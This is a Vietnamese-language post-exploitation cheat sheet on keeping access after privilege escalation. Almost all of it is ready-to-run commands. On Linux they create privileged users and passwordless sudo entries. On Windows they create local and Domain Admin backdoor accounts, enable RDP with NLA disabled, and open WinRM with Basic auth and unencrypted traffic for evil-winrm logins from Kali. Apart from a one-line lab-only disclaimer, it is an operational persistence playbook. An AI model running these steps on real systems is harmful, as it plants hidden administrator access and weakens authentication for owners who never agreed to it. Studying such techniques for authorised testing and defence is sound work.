# Tạo user sau khi leo quyền (Linux & Windows)

> Chỉ dùng trong lab hoặc hệ thống được phép kiểm thử.
> Cần shell **root** (Linux) hoặc **SYSTEM/Administrator** (Windows). Thay `<user>`, `<password>`, `<IP>`, `<DOMAIN>` bằng giá trị thực.
> Dùng password mạnh (12+ ký tự, có hoa/thường/số/ký tự đặc biệt) để không bị policy chặn.

## 1. Linux

### 1.1 Tạo user

```bash
useradd -m -s /bin/bash <user>
echo '<user>:<password>' | chpasswd
```

- Debian/Ubuntu có thể dùng `adduser <user>` (interactive).
- Alpine/BusyBox: `adduser -D -s /bin/sh <user>` rồi `echo '<user>:<password>' | chpasswd`.
- Kiểm tra: `id <user>`.

### 1.2 Add vào group sudo

Ubuntu/Debian:

```bash
usermod -aG sudo <user>
```

RHEL/CentOS/Rocky/Alma:

```bash
usermod -aG wheel <user>
```

Kiểm tra distro và group:

```bash
cat /etc/os-release
getent group sudo
getent group wheel
```

Nếu group chưa tồn tại: `groupadd sudo` (hoặc `groupadd wheel`).

> Group mới chỉ có hiệu lực sau khi user đăng nhập lại (hoặc `newgrp sudo`).

### 1.3 Sudoers NOPASSWD (tùy chọn)

```bash
echo '<user> ALL=(ALL:ALL) NOPASSWD:ALL' > /etc/sudoers.d/<user>
chmod 440 /etc/sudoers.d/<user>
visudo -c
```

Nếu muốn vẫn hỏi password:

```bash
echo '<user> ALL=(ALL:ALL) ALL' > /etc/sudoers.d/<user>
chmod 440 /etc/sudoers.d/<user>
```

### 1.4 Kiểm tra

```bash
id <user>
sudo -l -U <user>
su - <user>
sudo whoami
```

Kỳ vọng `sudo whoami` trả về `root`.

## 2. Windows

### 2.1 Tạo user local + add Administrators

cmd:

```cmd
net user <user> "<password>" /add
net user <user> /active:yes
net localgroup Administrators <user> /add
```

PowerShell:

```powershell
$p = ConvertTo-SecureString '<password>' -AsPlainText -Force
New-LocalUser -Name '<user>' -Password $p -PasswordNeverExpires
Add-LocalGroupMember -Group 'Administrators' -Member '<user>'
```

Nếu OS không phải tiếng Anh (tên group bị localize):

```powershell
Add-LocalGroupMember -Group (Get-LocalGroup -SID S-1-5-32-544) -Member '<user>'
```

Domain (cần quyền Domain Admin):

```cmd
net user <user> "<password>" /add /domain
net group "Domain Admins" <user> /add /domain
```

Kiểm tra:

```cmd
net user <user>
net localgroup Administrators
```

### 2.2 Bật RDP

```cmd
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="remote desktop" new enable=Yes
net localgroup "Remote Desktop Users" <user> /add
sc config TermService start= auto
net start TermService
```

Nếu tên rule firewall bị localize, mở theo port:

```cmd
netsh advfirewall firewall add rule name="RDP-3389" dir=in action=allow protocol=TCP localport=3389
```

Kiểm tra:

```cmd
netstat -ano | findstr :3389
qwinsta
```

Tùy chọn tắt NLA (một số client cũ cần):

```cmd
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v UserAuthentication /t REG_DWORD /d 0 /f
```

Từ Kali:

```bash
xfreerdp /v:<IP> /u:<user> /p:'<password>' /cert:ignore
# domain: thêm /d:<DOMAIN>
```

### 2.3 Bật WinRM cho evil-winrm

cmd:

```cmd
winrm quickconfig -q
winrm set winrm/config/service/auth @{Basic="true"}
winrm set winrm/config/service @{AllowUnencrypted="true"}
netsh advfirewall firewall add rule name="WinRM-5985" dir=in action=allow protocol=TCP localport=5985
net localgroup "Remote Management Users" <user> /add
```

PowerShell (quote `@{...}` để PowerShell không hiểu thành hashtable):

```powershell
Enable-PSRemoting -Force
winrm set winrm/config/service/auth '@{Basic="true"}'
winrm set winrm/config/service '@{AllowUnencrypted="true"}'
Set-Item WSMan:\localhost\Service\Auth\Basic -Value $true
Set-Item WSMan:\localhost\Service\AllowUnencrypted -Value $true
Restart-Service WinRM
```

Kiểm tra:

```cmd
winrm enumerate winrm/config/listener
netstat -ano | findstr :5985
```

Từ Kali:

```bash
evil-winrm -i <IP> -u <user> -p '<password>'
# domain: thêm -d <DOMAIN>
# HTTPS 5986: thêm -S
```

> User phải thuộc `Administrators` hoặc `Remote Management Users` thì WinRM mới cho đăng nhập.

### 2.4 Kiểm tra quyền

```cmd
net user <user>
net localgroup Administrators
whoami /groups
```

## 3. Checklist nhanh

| Bước | Linux | Windows |
|---|---|---|
| Tạo user | `useradd -m -s /bin/bash <user>` | `net user <user> "<password>" /add` |
| Đặt password | `echo '<user>:<password>' \| chpasswd` | có trong lệnh `net user` |
| Add quyền | `usermod -aG sudo <user>` (hoặc `wheel`) | `net localgroup Administrators <user> /add` |
| Remote access | SSH (mặc định) | RDP 3389 + WinRM 5985 (`evil-winrm`) |
| Kiểm tra | `id <user>` + `sudo -l -U <user>` | `net localgroup Administrators` + `evil-winrm -i <IP> ...` |

## 4. Lỗi thường gặp

| Hiện tượng | Nguyên nhân / xử lý |
|---|---|
| `net user` báo password không đủ phức tạp | Đổi password dài hơn, có hoa/thường/số/ký tự đặc biệt; hoặc kiểm tra `net accounts`. |
| `net user` access denied | Chưa phải Administrator/SYSTEM; leo quyền trước. |
| RDP connection refused | `TermService` chưa chạy hoặc firewall chặn 3389; kiểm tra `netstat -ano \| findstr :3389`. |
| evil-winrm báo auth failed | Chưa bật Basic auth, user không thuộc Administrators/Remote Management Users, hoặc WinRM chưa listen. |
| `winrm quickconfig` báo lỗi network profile | Đặt card mạng về Private: `Set-NetConnectionProfile -InterfaceAlias "Ethernet0" -NetworkCategory Private` (đổi tên card cho đúng). |
| `usermod: group 'sudo' does not exist` | Tạo group `groupadd sudo` hoặc dùng `wheel` tùy distro. |
| User mới không có sudo ngay | Group chỉ có hiệu lực sau khi login lại; dùng `newgrp sudo` hoặc `su - <user>`. |
